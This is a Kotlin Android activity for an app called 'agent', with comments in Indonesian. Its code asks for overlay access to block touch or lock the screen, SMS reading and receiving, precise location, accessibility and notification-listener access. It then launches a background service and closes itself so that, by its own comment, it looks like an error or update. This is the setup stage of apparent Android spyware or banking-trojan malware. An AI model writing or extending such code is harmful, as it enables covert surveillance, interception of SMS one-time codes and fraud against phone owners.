package com.example.agent

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        // 1. Minta Izin Overlay (Block Touch / Lock Screen)
        if (!Settings.canDrawOverlays(this)) {
            startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")))
        }

        // 2. Minta Izin Notifikasi (Biar service nggak dibunuh Android 13+)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED) {
                ActivityCompat.requestPermissions(this, arrayOf(Manifest.permission.POST_NOTIFICATIONS), 101)
            }
        }

        // 3. Minta Izin SMS & Lokasi (Runtime Permission)
        val permissions = arrayOf(
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION
        )
        
        var needPermission = false
        for (perm in permissions) {
            if (ContextCompat.checkSelfPermission(this, perm) != PackageManager.PERMISSION_GRANTED) {
                needPermission = true
                break
            }
        }
        
        if (needPermission) {
            ActivityCompat.requestPermissions(this, permissions, 102)
        }

        // 4. Minta Izin Aksesibilitas & Notifikasi Listener
        startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))

        // 5. Start Service (Jalan di background)
        val serviceIntent = Intent(this, AgentService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent)
        } else {
            startService(serviceIntent)
        }
        
        // 6. Tutup aplikasi biar keliatan kayak error/update
        finish()
    }
}
